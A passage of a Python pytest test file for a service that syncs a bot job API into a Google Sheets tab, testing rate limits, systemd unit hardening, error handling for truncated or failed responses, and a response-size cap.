    assert queue_card(harness, cmd_id="approval-0").status == "DUPLICATE"
    assert len([c for c in harness["bo"].calls if c["method"] == "POST"]) == 20
    assert queue_card(harness, "deny_card", cmd_id="denial").ok


def test_approval_limit_configuration(harness):
    from dataclasses import replace
    harness["bridge"].config = replace(harness["config"], approvals_per_hour=1)
    assert queue_card(harness, cmd_id="first").ok
    assert "hourly" in queue_card(harness, cmd_id="second").summary
    assert sb.BridgeConfig.from_env({"SPREADSHEET_ID": "abcdefghij", "SHEETS_BRIDGE_APPROVALS_PER_HOUR": "3"}).approvals_per_hour == 3


def test_systemd_unit_is_hardened():
    """Review Low: the unit carries the hardening verified to work in a user unit on the VPS."""
    unit = (Path(__file__).resolve().parents[1] / "deploy" / "bot-office-sheets-bridge.service").read_text()
    lines = {line.strip() for line in unit.splitlines() if line.strip() and not line.startswith("#")}
    for option in ("NoNewPrivileges=yes", "PrivateTmp=yes", "UMask=0077", "RestrictNamespaces=yes",
                   "RestrictSUIDSGID=yes", "LockPersonality=yes", "SystemCallArchitectures=native",
                   "RestrictAddressFamilies=AF_INET AF_INET6 AF_UNIX", "SystemCallFilter=@system-service"):
        assert option in lines
    # options that break (status 218) or are silently ignored in a user unit here stay out
    assert not any(line.startswith(("CapabilityBoundingSet", "PrivateDevices", "ProtectKernelModules",
                                    "ProtectHome", "ReadWritePaths")) for line in lines)


# --- Dec 3: the Bots tab was blanked by a truncated GET /v1/jobs ---


def _big_jobs_body(bot_id: str, size: int) -> bytes:
    job = {"id": "x" * 36, "bot_id": bot_id, "status": "succeeded", "outcome": "done",
           "created_at": "2026-12-02T00:00:00Z", "finished_at": "2026-12-02T00:01:00Z", "pad": "p" * 800}
    count = size // len(json.dumps(job)) + 1
    return json.dumps([job] * count).encode("utf-8")


def test_list_jobs_truncated_body_raises(harness):
    bo: FakeBotOfficeTransport = harness["bo"]
    body = _big_jobs_body(bo.bots[0]["id"], 8_100_000)
    assert len(body) > 8_000_000
    bo.overrides["/v1/jobs"] = (200, body[:8_000_000])  # what default_transport used to hand back
    bo.overrides["/v1/jobs/latest"] = (200, body[:8_000_000])
    client: sb.BotOfficeClient = harness["bridge"].bo
    with pytest.raises(sb.BridgeError):
        client.list_jobs()
    with pytest.raises(sb.BridgeError):
        client.list_latest_jobs()


@pytest.mark.parametrize("code", [401, 403, 404, 500])
@pytest.mark.parametrize("path", ["/v1/jobs", "/v1/jobs/latest", "/v1/tasks"])
def test_list_jobs_non_200_raises(harness, code, path):
    bo: FakeBotOfficeTransport = harness["bo"]
    bo.overrides[path] = (code, json.dumps({"detail": "nope"}).encode())
    client: sb.BotOfficeClient = harness["bridge"].bo
    method = {"/v1/jobs": client.list_jobs, "/v1/jobs/latest": client.list_latest_jobs,
              "/v1/tasks": client.list_tasks}[path]
    with pytest.raises(sb.BridgeError, match=str(code)):
        method()


@pytest.mark.parametrize("path", ["/v1/jobs", "/v1/jobs/latest", "/v1/tasks"])
def test_list_reads_reject_a_non_list_body(harness, path):
    bo: FakeBotOfficeTransport = harness["bo"]
    bo.overrides[path] = (200, json.dumps({"jobs": []}).encode())
    client: sb.BotOfficeClient = harness["bridge"].bo
    method = {"/v1/jobs": client.list_jobs, "/v1/jobs/latest": client.list_latest_jobs,
              "/v1/tasks": client.list_tasks}[path]
    with pytest.raises(sb.BridgeError, match="list"):
        method()


@pytest.mark.parametrize("failing", ["/v1/jobs/latest", "/v1/tasks"])
@pytest.mark.parametrize("how", ["truncated", "http401"])
def test_bots_tab_not_blanked_on_jobs_failure(harness, failing, how):
    bridge: sb.SheetsBridge = harness["bridge"]
    sheets: FakeSheetsTransport = harness["sheets"]
    bo: FakeBotOfficeTransport = harness["bo"]

    assert bridge.sync_state(force=False)[sb.TAB_BOTS] is True
    good = [list(row) for row in sheets.tabs[sb.TAB_BOTS]]
    web_lead = next(row for row in good[1:] if row[0] == bo.bots[0]["id"])
    assert web_lead[4:6] == ["2026-11-29T20:55:00Z", "done"]

    def bots_writes() -> int:
        return sum(1 for call in sheets.calls if call["method"] in ("PUT", "POST")
                   and sb.TAB_BOTS in urllib.parse.unquote(call["url"]))

    writes_before = bots_writes()
    bo.bots[0]["unread_count"] = 9  # the row hash would change, so a blank read would be written
    if how == "truncated":
        bo.overrides[failing] = (200, json.dumps(bo.jobs if "jobs" in failing else bo.tasks).encode()[:-5])
    else:
        bo.overrides[failing] = (401, b'{"detail": "Invalid or missing bearer token"}')
    with pytest.raises(sb.BridgeError):
        bridge.sync_state(force=False)
    assert bots_writes() == writes_before
    assert sheets.tabs[sb.TAB_BOTS] == good


def test_bots_rows_use_latest_endpoint(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    bo: FakeBotOfficeTransport = harness["bo"]
    web, dpe = bo.bots[0]["id"], bo.bots[1]["id"]
    bo.jobs = [
        {"id": "j1", "bot_id": web, "status": "succeeded", "outcome": "not_done: waiting on CI",
         "created_at": "2026-12-03T10:00:00Z", "started_at": "2026-12-03T10:00:05Z",
         "finished_at": "2026-12-03T10:07:00Z"},
        {"id": "j2", "bot_id": dpe, "status": "failed", "outcome": "blocked: no access",
         "created_at": "2026-12-03T09:00:00Z", "finished_at": "2026-12-03T09:02:00Z"},
    ]
    # the full list would say something else; it must never be read for the Bots tab
    bo.overrides["/v1/jobs"] = (500, b"{}")
    rows = {row[0]: row for row in bridge.build_bots_rows()}
    assert rows[web][4:6] == ["2026-12-03T10:07:00Z", "not_done: waiting on CI"]
    assert rows[dpe][4:6] == ["2026-12-03T09:02:00Z", "blocked: no access"]
    paths = [call["path"] for call in bo.calls if call["method"] == "GET"]
    assert "/v1/jobs/latest" in paths and "/v1/jobs" not in paths


def test_bots_rows_with_no_job_fall_back_to_updated_at(harness):
    bridge: sb.SheetsBridge = harness["bridge"]
    bo: FakeBotOfficeTransport = harness["bo"]
    bo.jobs = []
    rows = {row[0]: row for row in bridge.build_bots_rows()}
    assert rows[bo.bots[1]["id"]][4:6] == ["2026-11-29T21:05:00Z", ""]


class _BodyHandler:
    """A tiny local http.server answering every GET with ``size`` bytes (optionally without Content-Length)."""

    @staticmethod
    def serve(size: int, *, content_length: bool):
        import http.server
        import threading

        class Handler(http.server.BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.0"

            def do_GET(self):  # noqa: N802
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                if content_length:
                    self.send_header("Content-Length", str(size))
                self.end_headers()
                chunk = b"x" * 65536
                left = size
                try:
                    while left > 0:
                        self.wfile.write(chunk[:left])
                        left -= len(chunk)
                except (BrokenPipeError, ConnectionResetError):
                    pass

            def log_message(self, *args):  # noqa: ANN002
                pass

        server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        return server


@pytest.mark.parametrize("content_length", [True, False])
def test_default_transport_rejects_oversize(monkeypatch, content_length):
    monkeypatch.setattr(sb, "MAX_RESPONSE_BYTES", 100_000)
    server = _BodyHandler.serve(100_001, content_length=content_length)
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}/v1/jobs"
        with pytest.raises(sb.BridgeError, match="exceeds 100000 bytes"):
            sb.default_transport("GET", url, {})
    finally:
        server.shutdown()
        server.server_close()


@pytest.mark.parametrize("content_length", [True, False])
def test_default_transport_returns_a_body_at_the_cap(monkeypatch, content_length):
    monkeypatch.setattr(sb, "MAX_RESPONSE_BYTES", 100_000)
    server = _BodyHandler.serve(100_000, content_length=content_length)
    try:
        url = f"http://127.0.0.1:{server.server_address[1]}/v1/jobs"
        status, _, body = sb.default_transport("GET", url, {})
        assert status == 200 and len(body) == 100_000
    finally:
        server.shutdown()
        server.server_close()


def test_default_transport_cap_is_eight_megabytes():
    assert sb.MAX_RESPONSE_BYTES == 8_000_000
